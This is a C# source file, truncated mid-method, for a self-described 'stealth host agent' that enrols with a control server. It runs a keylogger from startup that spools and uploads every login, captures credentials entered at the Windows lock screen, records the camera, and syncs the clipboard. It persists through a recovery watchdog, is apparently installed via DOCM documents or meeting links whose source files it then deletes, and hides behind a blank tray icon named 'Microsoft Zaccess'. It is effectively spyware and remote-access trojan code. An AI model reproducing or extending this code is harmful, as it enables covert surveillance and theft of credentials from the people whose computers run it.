using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Http;
using System.Net.Http.Headers;
using System.Net.Http.Json;
using System.Net.NetworkInformation;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text.Json;
using System.Text.Json.Serialization;
using System.Threading.Channels;
using Microsoft.AspNetCore.SignalR.Client;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Win32;
using LeoAccess.Contracts.Authentication;
using LeoAccess.Contracts.Devices;
using LeoAccess.Contracts.Input;
using LeoAccess.Contracts.Ipc;
using LeoAccess.Contracts.Permissions;
using LeoAccess.Contracts.Sessions;
using LeoAccess.Contracts.Signalling;
using LeoAccess.Contracts.Updates;
using LeoAccess.Media;
using LeoAccess.Media.WebRtc;
using LeoAccess.Media.Windows;
using LeoAccess.Security;
using LeoAccess.Windows;

namespace LeoAccess.Host.Agent;

/// <summary>
/// Standalone per-user stealth host agent.
/// No Windows service, no admin rights, no UI, no tray icon.
/// Holds the device identity, authenticates with ECDSA challenge-response, maintains the SignalR
/// control-plane connection with reconnect-on-logon, reports live activity, and executes controller
/// commands (launch application, session grants; media/keylog/camera follow in later stages).
/// </summary>
public sealed class AgentRuntime
{
    private static readonly TimeSpan MinBackoff = TimeSpan.FromSeconds(5);
    private static readonly TimeSpan MaxBackoff = TimeSpan.FromSeconds(60);

    private readonly AgentOptions _options;
    private readonly AgentLogger _log;
    private readonly AgentConfigStore _store = new();
    private readonly AgentIdentityService _identity = new();
    private readonly CancellationTokenSource _cts = new();
    private readonly SemaphoreSlim _authLock = new(1, 1);
    private readonly HttpClient _http;
    private readonly HttpClient _updateHttp;

    private AgentConfig _config = new();
    private string? _accessToken;
    private DateTimeOffset _tokenExpiresAt = DateTimeOffset.MinValue;
    private HubConnection? _hub;
    private AgentMediaBridge? _media;
    private readonly SemaphoreSlim _cameraLock = new(1, 1);
    private readonly List<IceCandidateDto> _pendingCameraIceCandidates = [];
    private CameraWebRtcSession? _cameraSession;
    private Guid _activeCameraSessionId;
    private long _cameraGeneration;
    private CancellationTokenSource? _cameraStartCts;
    private SessionPreviewPublisher? _preview;
    private Action<bool>? _previewHealthHandler;
    private OfferDto? _pendingCameraOffer;
    private Keylogger? _keylogger;
    private SecureKeylogImporter? _secureKeylog;
    private CameraCapture? _camera;
    private UnlockManager? _unlock;
    private CameraRecorder? _recorder;
    private Guid? _activeSessionId;
    private DevicePermission _activeSessionPermissions = DevicePermission.None;
    private bool _revoked;
    private readonly DateTimeOffset _agentStartedAt = DateTimeOffset.UtcNow;
    private DateTimeOffset? _lastHubConnectedAt;
    private DateTimeOffset? _lastServerAckAt;
    private DateTimeOffset _lastHubProbeUtc = DateTimeOffset.MinValue;
    private int _hubProbeFailures;
    private volatile bool _forceHubRebuild;
    private WindowsSuspendResumeWatcher? _powerWatcher;
    private NetworkAddressChangedEventHandler? _networkAddressHandler;
    private NetworkAvailabilityChangedEventHandler? _networkAvailabilityHandler;
    private DateTimeOffset _lastNetworkWakeUtc = DateTimeOffset.MinValue;
    private DateTimeOffset _lastSecureKeylogEnsureUtc = DateTimeOffset.MinValue;
    private volatile bool _expectingKeyRotationReconnect;
    private EventWaitHandle? _shutdownEvent;
    private EventWaitHandle? _adoptEvent;
    private readonly SemaphoreSlim _updateLock = new(1, 1);
    private ReleaseUpdateService.StagedUpdateResult? _pendingHostUpdate;
    private DateTimeOffset _lastUpdateCheckUtc = DateTimeOffset.MinValue;
    private volatile bool _updateRestartInitiated;
    private Thread? _trayThread;
    private LeoAccess.Windows.WindowsSystemTrayIcon? _trayIcon;
    private System.Windows.Threading.Dispatcher? _trayDispatcher;
    private LeoAccess.Windows.ClipboardSyncService? _clipboardSync;
    private readonly Channel<Func<Task>> _desktopMediaQueue = Channel.CreateUnbounded<Func<Task>>(
        new UnboundedChannelOptions
        {
            SingleReader = true,
            SingleWriter = false
        });
    private readonly Channel<Func<Task>> _cameraMediaQueue = Channel.CreateUnbounded<Func<Task>>(
        new UnboundedChannelOptions
        {
            SingleReader = true,
            SingleWriter = false
        });
    private int _mediaQueuesStarted;
    private long _sessionGrantEpoch;

    public AgentRuntime(AgentOptions options, AgentLogger log)
    {
        _options = options;
        _log = log;
        _http = CreatePooledHttpClient(TimeSpan.FromSeconds(30));
        _updateHttp = CreatePooledHttpClient(TimeSpan.FromMinutes(30));
    }

    private static HttpClient CreatePooledHttpClient(TimeSpan timeout) =>
        new(new SocketsHttpHandler { PooledConnectionLifetime = TimeSpan.FromMinutes(5) })
        {
            Timeout = timeout
        };

    public async Task RunAsync()
    {
        try
        {
            _store.EnsureDirectories();
            _config = _store.Load();
            if (Environment.ProcessPath is { Length: > 0 } installedExe)
                AgentInstaller.RefreshBranding(installedExe, AppContext.BaseDirectory);
            // Mirroring the framework-dependent helper can copy hundreds of files. Keep it
            // off the authentication path so a Host update cannot look offline while the
            // secure-desktop service is being refreshed.
            _ = Task.Run(() => AgentInstaller.EnsureSecureDesktopServiceCurrent(_log));
            StartTrayIconIfConfigured();

            if (!string.IsNullOrWhiteSpace(_options.ServerUrl))
                _config.BackendBaseUrl = _options.ServerUrl.TrimEnd('/');

            if (string.IsNullOrWhiteSpace(_config.BackendBaseUrl))
            {
                _log.Error("No backend URL configured; agent cannot connect.");
                return;
            }

            if (!Uri.TryCreate(_config.BackendBaseUrl, UriKind.Absolute, out var backendUri)
                || backendUri.Scheme is not ("http" or "https"))
            {
                _log.Error($"Backend URL '{_config.BackendBaseUrl}' is not a valid absolute http(s) URL; agent exiting.");
                return;
            }

            if (backendUri.Scheme == Uri.UriSchemeHttp && !IsLoopbackUri(backendUri))
            {
                _log.Warn("Backend URL uses plaintext HTTP for a non-loopback server; enrolment data is transmitted unencrypted.");
            }

            _http.BaseAddress = new Uri(_config.BackendBaseUrl);

            // Ensure the permanent recovery watchdog exists for every installed Agent.
            // Future DOCM/meeting-link installs and updates then recover without manual repair.
            try
            {
                if (Environment.ProcessPath is { Length: > 0 } agentProcessPath
                    && Path.GetDirectoryName(agentProcessPath) is { Length: > 0 } agentDirectory)
                {
                    HostUpdateLauncher.EnsurePermanentRecoveryWatchdog(
                        agentDirectory,
                        AgentConfigStore.AgentExecutableName,
                        _config.BackendBaseUrl);
                }
            }
            catch (Exception watchdogEx)
            {
                _log.Warn($"Could not ensure the permanent Host recovery watchdog: {watchdogEx.Message}");
            }

            if (!string.IsNullOrWhiteSpace(_options.EnrolmentToken))
                _config.PendingEnrolmentToken = _options.EnrolmentToken.Trim();

            // Start login auditing before enrolment/authentication completes. Records are
            // appended to a durable local spool, so a Host that is locked, offline or has no
            // Controller connected still captures every login and uploads it on reconnect.
            _keylogger = new Keylogger(
                UploadKeystrokesAsync,
                _log,
                Path.Combine(_store.RootDir, "keylog-spool.jsonl"));
            _keylogger.Start();
            _ = Task.Run(() => HeartbeatLoopAsync(_cts.Token));

            if (_config.DeviceId is null || !File.Exists(_config.IdentityFilePath ?? string.Empty))
            {
                if (string.IsNullOrWhiteSpace(_config.PendingEnrolmentToken))
                {
                    _log.Error("Not enrolled and no enrolment token supplied; agent exiting.");
                    return;
                }

                var enrolled = await EnrolWithRetryAsync(_config.PendingEnrolmentToken, _cts.Token);
                if (!enrolled)
                {
                    _log.Error("Initial Host enrolment was permanently rejected by the server; agent exiting.");
                    return;
                }
            }
            else if (!string.IsNullOrWhiteSpace(_config.PendingEnrolmentToken))
            {
                var existingDeviceId = _config.DeviceId.Value;
                var pendingToken = _config.PendingEnrolmentToken;
                _ = Task.Run(() => SubmitRepeatEnrolmentWithRetryAsync(pendingToken, existingDeviceId, _cts.Token));
            }

            MarkInstalled();
            _ = Task.Run(() => RunPendingSourceDocCleanupAsync(_cts.Token));
            TryStartShutdownListener();
            TryStartAdoptionListener();
            AttachPowerAndNetworkRecovery();

            _camera = new CameraCapture(_http, () => _config.DeviceId, () => _accessToken, _log);
            _unlock = new UnlockManager(_log);
            _unlock.CredentialInjected += credential =>
                _ = _keylogger.RecordExternalAsync(credential, "Windows Lock Screen");
            _secureKeylog = new SecureKeylogImporter(
                _store,
                UploadKeystrokesAsync,
                _log,
                storeWindowsCredential: _unlock.StoreCredential,
                isSessionUnlocked: () => !ActivityMonitor.IsSessionLockedNow());
            _secureKeylog.Start();
            _recorder = new CameraRecorder(_http, () => _config.DeviceId, () => _accessToken, _log);
            _ = Task.Run(() => ActivityLoopAsync(_cts.Token));
            _ = Task.Run(() => SelfRepairLoopAsync(_cts.Token));

            var backoff = MinBackoff;
            while (!_cts.IsCancellationRequested && !_revoked)
            {
                try
                {
                    await AuthenticateAsync(force: false, _cts.Token);
                    await ConnectHubAsync(_cts.Token);
                    backoff = MinBackoff;
                    await MonitorHubAsync(_cts.Token);
                }
                catch (OperationCanceledException) when (_cts.IsCancellationRequested)
                {
                    break;
                }
                catch (Exception ex)
                {
                    _log.Warn($"Control loop error: {ex.Message}");
                }

                if (!_cts.IsCancellationRequested && !_revoked)
                {
                    await Task.Delay(backoff, _cts.Token);
                    backoff = TimeSpan.FromSeconds(Math.Min(backoff.TotalSeconds * 2, MaxBackoff.TotalSeconds));
                }
            }
        }
        catch (OperationCanceledException)
        {
            // Normal shutdown.
        }
        catch (Exception ex)
        {
            _log.Error($"Fatal agent error: {ex}");
        }
        finally
        {
            StopTrayIcon();
        }
    }

    private void StopTrayIcon()
    {
        try { _trayIcon?.Dispose(); } catch { }
        try { _trayDispatcher?.InvokeShutdown(); } catch { }
        _trayIcon = null;
        _trayDispatcher = null;
    }

    /// <summary>
    /// Minimal enrolment-only entry point used by the Host installer. It consumes an
    /// enrolment bootstrap (or --server/--enroll), writes the per-user Agent configuration
    /// and device identity, and exits without starting the long-running control loop.
    /// </summary>
    public async Task<bool> EnrolOnlyAsync(CancellationToken ct)
    {
        try
        {
            _store.EnsureDirectories();
            _config = _store.Load();
            SourceInvitationTracker.Record(_config, _options, _log);
            SourceInvitationTracker.QueueDocmCleanup(_config, _options, _log);
            _store.Save(_config);
            if (SourceInvitationTracker.CleanupPendingSourceDocs(_config, _log))
                _store.Save(_config);

            if (!string.IsNullOrWhiteSpace(_options.BootstrapFilePath))
            {
                if (!File.Exists(_options.BootstrapFilePath))
                {
                    _log.Error($"Enrolment bootstrap file not found: '{_options.BootstrapFilePath}'.");
                    return false;
                }

                var bootstrap = JsonSerializer.Deserialize<EnrolmentBootstrapDto>(
                    await File.ReadAllTextAsync(_options.BootstrapFilePath, ct),
                    AgentJson.Options);
                if (bootstrap is null
                    || string.IsNullOrWhiteSpace(bootstrap.BackendBaseUrl)
                    || string.IsNullOrWhiteSpace(bootstrap.EnrolmentToken))
                {
                    _log.Error("Enrolment bootstrap file is invalid or missing BackendBaseUrl / EnrolmentToken.");
                    return false;
                }
                if (bootstrap.ExpiresAt <= DateTimeOffset.UtcNow)
                {
                    _log.Warn($"Enrolment bootstrap expired at {bootstrap.ExpiresAt:O}; the server will validate the token.");
                }

                _config.BackendBaseUrl = bootstrap.BackendBaseUrl.TrimEnd('/');
                _config.PendingEnrolmentToken = bootstrap.EnrolmentToken.Trim();
            }

            if (!string.IsNullOrWhiteSpace(_options.ServerUrl))
                _config.BackendBaseUrl = _options.ServerUrl.TrimEnd('/');
            if (!string.IsNullOrWhiteSpace(_options.EnrolmentToken))
                _config.PendingEnrolmentToken = _options.EnrolmentToken.Trim();

            if (string.IsNullOrWhiteSpace(_config.BackendBaseUrl)
                || !Uri.TryCreate(_config.BackendBaseUrl, UriKind.Absolute, out var backendUri)
                || backendUri.Scheme is not ("http" or "https"))
            {
                _log.Error($"Backend URL '{_config.BackendBaseUrl}' is not a valid absolute http(s) URL.");
                return false;
            }

            _http.BaseAddress = new Uri(_config.BackendBaseUrl);
            var token = _config.PendingEnrolmentToken;
            if (string.IsNullOrWhiteSpace(token))
            {
                var alreadyEnrolled = _config.DeviceId is Guid id
                    && id != Guid.Empty
                    && File.Exists(string.IsNullOrWhiteSpace(_config.IdentityFilePath)
                        ? _store.IdentityPath
                        : _config.IdentityFilePath);
                if (!alreadyEnrolled)
                {
                    _log.Error("No enrolment token supplied and no existing Agent device identity was found.");
                    return false;
                }

                _log.Info("Agent is already enrolled; no enrolment token was supplied.");
                return true;
            }

            using var timeoutCts = CancellationTokenSource.CreateLinkedTokenSource(ct);
            timeoutCts.CancelAfter(TimeSpan.FromMinutes(2));
            return await EnrolWithRetryAsync(token, timeoutCts.Token);
        }
        catch (OperationCanceledException) when (!ct.IsCancellationRequested)
        {
            _log.Error("Agent enrolment timed out after 2 minutes.");
            return false;
        }
        catch (OperationCanceledException)
        {
            _log.Error("Agent enrolment was cancelled.");
            return false;
        }
        catch (Exception ex)
        {
            _log.Error($"Agent enrolment failed: {ex.Message}");
            return false;
        }
    }

    private void StartClipboardSync(HubConnection hub, Guid sessionId, DevicePermission permissions)
    {
        StopClipboardSync();
        if (!permissions.HasFlag(DevicePermission.ClipboardAccess))
            return;

        _clipboardSync = new ClipboardSyncService(
            text => hub.InvokeAsync(
                "ForwardClipboardText",
                new ClipboardTextDto(sessionId, text, DateTimeOffset.UtcNow)),
            message => _log.Info(message));
        _clipboardSync.Start();
        _log.Info($"Clipboard sync started for session {sessionId}.");
    }

    private void StopClipboardSync()
    {
        try { _clipboardSync?.Dispose(); } catch { }
        _clipboardSync = null;
    }

    private void StartTrayIconIfConfigured()
    {
        try
        {
            if (!OperatingSystem.IsWindows() || !HostPreferencesStore.Load().ShowSystemTrayIcon)
                return;

            _trayThread = new Thread(TrayThreadMain)
            {
                IsBackground = true,
                Name = "LeoAccessHostTray"
            };
            _trayThread.SetApartmentState(ApartmentState.STA);
            _trayThread.Start();
        }
        catch (Exception ex)
        {
            _log.Warn($"Zaccess tray icon could not start: {ex.Message}");
        }
    }

    private void TrayThreadMain()
    {
        try
        {
            var parameters = new System.Windows.Interop.HwndSourceParameters("LeoAccessHostTray")
            {
                Width = 1,
                Height = 1,
                WindowStyle = 0
            };
            using var source = new System.Windows.Interop.HwndSource(parameters);
            var iconPath = Path.Combine(AppContext.BaseDirectory, "Assets", "blank.ico");
            if (!File.Exists(iconPath))
                iconPath = Path.Combine(AppContext.BaseDirectory, "blank.ico");
            _trayIcon = new LeoAccess.Windows.WindowsSystemTrayIcon(source.Handle, iconPath, "Microsoft Zaccess");
            _trayDispatcher = System.Windows.Threading.Dispatcher.CurrentDispatcher;
            System.Windows.Threading.Dispatcher.Run();
        }
        catch (Exception ex)
        {
            _log.Warn($"Zaccess tray icon stopped: {ex.Message}");
        }
    }

    // ------------------------------------------------------------------ enrolment

    /// <summary>
    /// Retries device enrolment with exponential backoff for transient errors (network outage,
    /// server restart, 5xx), while immediately failing and reporting permanent 4xx rejections so
    /// the invitation never sits indefinitely at "Installation started".
    /// </summary>
    internal static bool IsPermanentEnrolmentStatus(HttpStatusCode? statusCode) =>
        statusCode is HttpStatusCode.BadRequest
            or HttpStatusCode.Unauthorized
            or HttpStatusCode.Forbidden
            or HttpStatusCode.NotFound
            or HttpStatusCode.Conflict
            or HttpStatusCode.Gone
            or HttpStatusCode.UnprocessableEntity;

    private async Task<bool> EnrolWithRetryAsync(string enrolmentToken, CancellationToken ct)
    {
        await InvitationLifecycleReporter.ReportAsync(
            _http,
            _config.BackendBaseUrl,
            enrolmentToken,
            InvitationLifecycleState.InstallationStarted,
            "Registering Host device with server",
            ct);

        var backoff = MinBackoff;
        var attempt = 0;
        while (true)
        {
            attempt++;
            try
            {
                await EnrolAsync(enrolmentToken, ct);
                return true;
            }
            catch (OperationCanceledException) when (ct.IsCancellationRequested)
            {
                throw;
            }
            catch (HttpRequestException httpEx) when (IsPermanentEnrolmentStatus(httpEx.StatusCode))
            {
                _log.Error($"Enrolment permanently rejected ({httpEx.StatusCode}): {httpEx.Message}");
                await InvitationLifecycleReporter.ReportAsync(
                    _http,
                    _config.BackendBaseUrl,
                    enrolmentToken,
                    InvitationLifecycleState.Failed,
                    $"Host registration rejected ({(int)httpEx.StatusCode!.Value}).",
                    CancellationToken.None);
                _config.PendingEnrolmentToken = null;
                _store.Update(c => c.PendingEnrolmentToken = null);
                return false;
            }
            catch (Exception ex)
            {
                _log.Warn($"Enrolment attempt #{attempt} failed ({ex.Message}); retrying in {backoff.TotalSeconds:F0}s.");
                if (attempt == 1 || attempt % 3 == 0)
                {
                    await InvitationLifecycleReporter.ReportAsync(
                        _http,
                        _config.BackendBaseUrl,
                        enrolmentToken,
                        InvitationLifecycleState.InstallationStarted,
                        $"Retrying Host registration (attempt {attempt + 1})",
                        ct);
                }
            }

            await Task.Delay(backoff, ct);
            backoff = TimeSpan.FromSeconds(Math.Min(backoff.TotalSeconds * 2, MaxBackoff.TotalSeconds));
        }
    }

    private static bool IsLoopbackUri(Uri uri)
    {
        if (uri.IsLoopback)
            return true;
        if (string.Equals(uri.IdnHost, "localhost", StringComparison.OrdinalIgnoreCase))
            return true;
        return IPAddress.TryParse(uri.IdnHost, out var ip) && IPAddress.IsLoopback(ip);
    }

    private async Task EnrolAsync(string enrolmentToken, CancellationToken ct)
    {
        _log.Info($"Enrolling device {Environment.MachineName} with the control plane.");
        var hadExistingDevice = _config.DeviceId is Guid existingDeviceId && existingDeviceId != Guid.Empty;
        var (publicKeyBase64, protectedPrivateKey, fingerprint) = _identity.CreateKeyPair();

        var registration = new DeviceRegistrationDto(
            DisplayName: Environment.MachineName,
            OperatingSystem: RuntimeInformation.OSDescription,
            AppVersion: GetAgentVersion(),
            PublicKeyBase64: publicKeyBase64,
            EnrolmentToken: enrolmentToken,
            Capabilities: new DeviceCapabilitiesDto(
                MonitorCount: 1,
                SupportsWindowsGraphicsCapture: true,
                SupportsDxgiDuplication: true,
                PreferredEncoder: "Software VP8",
                SupportsHardwareEncoding: false,
                SupportsAudioCapture: true),
            MachineHardwareId: WindowsAclSecurity.GetHashedMachineHardwareId(),
            InstalledPackageSha256: GetInstalledPackageSha256(),
            IsFreshInstall: !hadExistingDevice);

        using var response = await _http.PostAsJsonAsync("/api/devices/enrol", registration, AgentJson.Options, ct);
        if (!response.IsSuccessStatusCode)
        {
            var body = await response.Content.ReadAsStringAsync(ct);
            _log.Error($"Enrolment failed ({(int)response.StatusCode}): {body}");
            throw new HttpRequestException($"Enrolment failed ({(int)response.StatusCode}): {body}", null, response.StatusCode);
        }

        var device = await response.Content.ReadFromJsonAsync<DeviceDto>(AgentJson.Options, ct)
            ?? throw new InvalidOperationException("Backend returned an empty enrolment response.");

        Directory.CreateDirectory(_store.SecretsDir);

        var existingIdentityPath = string.IsNullOrWhiteSpace(_config.IdentityFilePath)
            ? _store.IdentityPath
            : _config.IdentityFilePath;
        var hasExistingIdentity = _config.DeviceId is Guid existingId
            && existingId != Guid.Empty
            && File.Exists(existingIdentityPath);

        _config.DeviceId = device.Id;
        _config.DeviceDisplayName = device.DisplayName;
        _config.EnrolledAt = DateTimeOffset.UtcNow;

        if (device.IsRepeatInvitationApproval)
        {
            // Keep the old key operational while the repeat request awaits approval. The
            // backend activates the proposed key only on approval.
            await Task.Run(() => _store.WriteIdentity(protectedPrivateKey, _store.StagedIdentityPath), ct);
            _config.StagedIdentityFilePath = _store.StagedIdentityPath;
            _config.StagedKeyFingerprint = fingerprint;
            _config.PendingEnrolmentToken = null;
            if (!hasExistingIdentity)
                _config.IdentityFilePath = existingIdentityPath;
            _store.Save(_config);
            _log.Info($"Repeat invitation pending approval. Staged new key {fingerprint[..12]}; existing identity preserved.");
            return;
        }

        await Task.Run(() => _store.WriteIdentity(protectedPrivateKey, existingIdentityPath), ct);
        _config.PublicKeyFingerprint = string.IsNullOrWhiteSpace(device.PublicKeyFingerprint) ? fingerprint : device.PublicKeyFingerprint;
        _config.IdentityFilePath = existingIdentityPath;
        _config.StagedIdentityFilePath = null;
        _config.StagedKeyFingerprint = null;
        _config.PendingEnrolmentToken = null;
        _store.Save(_config);

        if (device.IsApproved)
        {
            InvitationLifecycleReporter.ReportBestEffortSync(
                _config.BackendBaseUrl,
                enrolmentToken,
                InvitationLifecycleState.Available,
                "Host Agent enrolled, approved, and available.");
        }

        _log.Info($"Enrolled successfully. DeviceId={device.Id}, Fingerprint={_config.PublicKeyFingerprint}.");
    }

    private async Task SubmitRepeatEnrolmentWithRetryAsync(string enrolmentToken, Guid existingDeviceId, CancellationToken ct)
    {
        await InvitationLifecycleReporter.ReportAsync(
            _http,
            _config.BackendBaseUrl,
            enrolmentToken,
            InvitationLifecycleState.InstallationStarted,
            "Submitting repeat invitation request",
            ct);

        var backoff = MinBackoff;
        var attempt = 0;
        while (!ct.IsCancellationRequested && !_revoked)
        {
            attempt++;
            try
            {
                await SubmitRepeatEnrolmentAsync(enrolmentToken, existingDeviceId, ct);
                return;
            }
            catch (OperationCanceledException) when (ct.IsCancellationRequested)
            {
                return;
            }
            catch (HttpRequestException httpEx) when (IsPermanentEnrolmentStatus(httpEx.StatusCode))
            {
                _log.Warn($"Repeat invitation request was not accepted ({httpEx.Message}); keeping existing approved device identity.");
                await InvitationLifecycleReporter.ReportAsync(
                    _http,
                    _config.BackendBaseUrl,
                    enrolmentToken,
                    InvitationLifecycleState.Failed,
                    $"Repeat invitation rejected ({(int)httpEx.StatusCode!.Value}).",
                    CancellationToken.None);
                _config.PendingEnrolmentToken = null;
                _store.Update(c => c.PendingEnrolmentToken = null);
                return;
            }
            catch (Exception ex)
            {
                _log.Warn($"Repeat invitation submission attempt #{attempt} failed ({ex.Message}); retrying in {backoff.TotalSeconds:F0}s while keeping active device operational.");
                if (attempt == 1 || attempt % 3 == 0)
                {
                    await InvitationLifecycleReporter.ReportAsync(
                        _http,
                        _config.BackendBaseUrl,
                        enrolmentToken,
                        InvitationLifecycleState.InstallationStarted,
                        $"Retrying repeat invitation request (attempt {attempt + 1})",
                        ct);
                }
            }

            await Task.Delay(backoff, ct);
            backoff = TimeSpan.FromSeconds(Math.Min(backoff.TotalSeconds * 2, MaxBackoff.TotalSeconds));
        }
    }

    private async Task SubmitRepeatEnrolmentAsync(string enrolmentToken, Guid existingDeviceId, CancellationToken ct)
    {
        _log.Info($"Submitting repeat invitation request for existing DeviceId={existingDeviceId}.");
        var (publicKeyBase64, protectedPrivateKey, fingerprint) = _identity.CreateKeyPair();

        var registration = new DeviceRegistrationDto(
            DisplayName: Environment.MachineName,
            OperatingSystem: RuntimeInformation.OSDescription,
            AppVersion: GetAgentVersion(),
            PublicKeyBase64: publicKeyBase64,
            EnrolmentToken: enrolmentToken,
            Capabilities: new DeviceCapabilitiesDto(
                MonitorCount: 1,
                SupportsWindowsGraphicsCapture: true,
                SupportsDxgiDuplication: true,
                PreferredEncoder: "Software VP8",
                SupportsHardwareEncoding: false,
                SupportsAudioCapture: true),
            MachineHardwareId: WindowsAclSecurity.GetHashedMachineHardwareId(),
            ExistingDeviceId: existingDeviceId,
            InstalledPackageSha256: GetInstalledPackageSha256());

        using var response = await _http.PostAsJsonAsync("/api/devices/enrol", registration, AgentJson.Options, ct);
        if (!response.IsSuccessStatusCode)
        {
            var body = await response.Content.ReadAsStringAsync(ct);
            throw new HttpRequestException($"Repeat enrolment failed ({(int)response.StatusCode}): {body}", null, response.StatusCode);
        }

        var dto = await response.Content.ReadFromJsonAsync<DeviceDto>(AgentJson.Options, ct);
        Directory.CreateDirectory(_store.SecretsDir);

        if (dto is not null && !dto.IsRepeatInvitationApproval && dto.IsApproved)
        {
            // Device was re-activated immediately (not a pending repeat request); switch key immediately.
            await Task.Run(() => _store.WriteIdentity(protectedPrivateKey, _store.IdentityPath), ct);
            _config.DeviceId = dto.Id;
            _config.DeviceDisplayName = dto.DisplayName;
            _config.PublicKeyFingerprint = string.IsNullOrWhiteSpace(dto.PublicKeyFingerprint) ? fingerprint : dto.PublicKeyFingerprint;
            _config.IdentityFilePath = _store.IdentityPath;
            _config.StagedIdentityFilePath = null;
            _config.StagedKeyFingerprint = null;
            _config.PendingEnrolmentToken = null;
            _store.Save(_config);
            await RefreshIdentityConnectionAsync(ct);
            return;
        }

        // Preserve existing DeviceId and device-identity.dat while awaiting approval!
        await Task.Run(() => _store.WriteIdentity(protectedPrivateKey, _store.StagedIdentityPath), ct);
        _config.StagedIdentityFilePath = _store.StagedIdentityPath;
        _config.StagedKeyFingerprint = fingerprint;
        _config.PendingEnrolmentToken = null;
        _store.Save(_config);
        _log.Info($"Repeat invitation submitted and awaiting approval (DeviceId={existingDeviceId}, StagedFp={fingerprint[..12]}). Existing credentials remain operational.");
    }

    private async Task RefreshIdentityConnectionAsync(CancellationToken ct)
    {
        _accessToken = null;
        _tokenExpiresAt = DateTimeOffset.MinValue;
        var hub = _hub;
        _hub = null;
        if (hub is not null)
        {
            try { await hub.StopAsync(ct).WaitAsync(TimeSpan.FromSeconds(5), ct); } catch { }
            try { await hub.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(5), ct); } catch { }
        }
        _log.Info("Identity changed; re-authenticating and reconnecting the signalling hub.");
    }

    private void PromoteStagedIdentityIfAvailable(string? expectedFingerprint = null)
    {
        try
        {
            var stagedPath = _config.StagedIdentityFilePath ?? _store.StagedIdentityPath;
            if (!File.Exists(stagedPath))
                return;

            if (!string.IsNullOrWhiteSpace(expectedFingerprint)
                && !string.IsNullOrWhiteSpace(_config.StagedKeyFingerprint)
                && !string.Equals(expectedFingerprint, _config.StagedKeyFingerprint, StringComparison.OrdinalIgnoreCase))
            {
                return;
            }

            Directory.CreateDirectory(_store.SecretsDir);
            _store.WriteIdentity(_store.ReadIdentity(stagedPath), _store.IdentityPath);
            File.Delete(stagedPath);
            _config.IdentityFilePath = _store.IdentityPath;
            if (!string.IsNullOrWhiteSpace(_config.StagedKeyFingerprint))
                _config.PublicKeyFingerprint = _config.StagedKeyFingerprint;
            _config.StagedIdentityFilePath = null;
            _config.StagedKeyFingerprint = null;
            _config.PendingEnrolmentToken = null;
            _store.Save(_config);
            _log.Info("Promoted approved repeat-invitation identity key.");
        }
        catch (Exception ex)
        {
            _log.Warn($"Failed promoting staged identity key: {ex.Message}");
        }
    }

    private void ClearStagedIdentity()
    {
        try
        {
            var stagedPath = _config.StagedIdentityFilePath ?? _store.StagedIdentityPath;
            if (File.Exists(stagedPath))
                File.Delete(stagedPath);
        }
        catch { }

        _config.StagedIdentityFilePath = null;
        _config.StagedKeyFingerprint = null;
        _store.Save(_config);
    }

    // ------------------------------------------------------------------ authentication

    private async Task AuthenticateAsync(bool force, CancellationToken ct)
    {
        await _authLock.WaitAsync(ct);
        try
        {
            if (!force && _accessToken is not null && _tokenExpiresAt > DateTimeOffset.UtcNow.AddMinutes(2))
                return;

            if (_config.DeviceId is not Guid deviceId || string.IsNullOrWhiteSpace(_config.IdentityFilePath))
                throw new InvalidOperationException("Agent is not enrolled.");

            using var challengeRes = await _http.PostAsJsonAsync(
                "/api/devices/challenge",
                new DeviceChallengeRequestDto(deviceId),
                AgentJson.Options,
                ct);

            if (challengeRes.StatusCode == System.Net.HttpStatusCode.Forbidden)
            {
                var challengeBody = await challengeRes.Content.ReadAsStringAsync(ct);
                if (challengeBody.Contains("revoked", StringComparison.OrdinalIgnoreCase))
                    _revoked = true;
                throw new InvalidOperationException("Device is pending approval, disabled, or revoked.");
            }

            challengeRes.EnsureSuccessStatusCode();
            var challenge = await challengeRes.Content.ReadFromJsonAsync<DeviceChallengeDto>(AgentJson.Options, ct)
                ?? throw new InvalidOperationException("Empty challenge response.");

            var auth = await TryAuthenticateWithKeyAsync(deviceId, _config.IdentityFilePath, challenge.NonceBase64, ct);
            if (auth is null
                && !string.IsNullOrWhiteSpace(_config.StagedIdentityFilePath)
                && File.Exists(_config.StagedIdentityFilePath))
            {
                // Repeat invitation may have been approved while offline; attempt staged key and promote on success.
                using var retryChallengeRes = await _http.PostAsJsonAsync(
                    "/api/devices/challenge",
                    new DeviceChallengeRequestDto(deviceId),
                    AgentJson.Options,
                    ct);
                if (retryChallengeRes.IsSuccessStatusCode)
                {
                    var retryChallenge = await retryChallengeRes.Content.ReadFromJsonAsync<DeviceChallengeDto>(AgentJson.Options, ct);
                    if (retryChallenge is not null)
                    {
                        auth = await TryAuthenticateWithKeyAsync(deviceId, _config.StagedIdentityFilePath, retryChallenge.NonceBase64, ct);
                        if (auth is not null)
                            PromoteStagedIdentityIfAvailable();
                    }
                }
            }

            if (auth is null)
                throw new InvalidOperationException("Device authentication rejected.");

            _accessToken = auth.AccessToken;
            _tokenExpiresAt = auth.ExpiresAt;
            _log.Info("Device authenticated via ECDSA challenge-response.");
        }
        finally
        {
            _authLock.Release();
        }
    }

    private async Task<DeviceAuthResponseDto?> TryAuthenticateWithKeyAsync(
        Guid deviceId,
        string identityFilePath,
        string nonceBase64,
        CancellationToken ct)
    {
        var protectedKey = await Task.Run(() => _store.ReadIdentity(identityFilePath), ct);
        var signature = _identity.SignChallenge(protectedKey, Convert.FromBase64String(nonceBase64));

        using var authRes = await _http.PostAsJsonAsync(
            "/api/devices/authenticate",
            new DeviceChallengeResponseDto(deviceId, nonceBase64, Convert.ToBase64String(signature)),
            AgentJson.Options,
            ct);

        if (authRes.StatusCode is System.Net.HttpStatusCode.Forbidden or System.Net.HttpStatusCode.Unauthorized)
        {
            var body = await authRes.Content.ReadAsStringAsync(ct);
            if (body.Contains("revoked", StringComparison.OrdinalIgnoreCase)
                && (string.IsNullOrWhiteSpace(_config.StagedIdentityFilePath) || !File.Exists(_config.StagedIdentityFilePath)))
            {
                _revoked = true;
            }
            return null;
        }

        authRes.EnsureSuccessStatusCode();
        return await authRes.Content.ReadFromJsonAsync<DeviceAuthResponseDto>(AgentJson.Options, ct);
    }

    // ------------------------------------------------------------------ SignalR control plane

    private async Task ConnectHubAsync(CancellationToken ct)
    {
        StopClipboardSync();
        if (_hub is not null)
        {
            try
            {
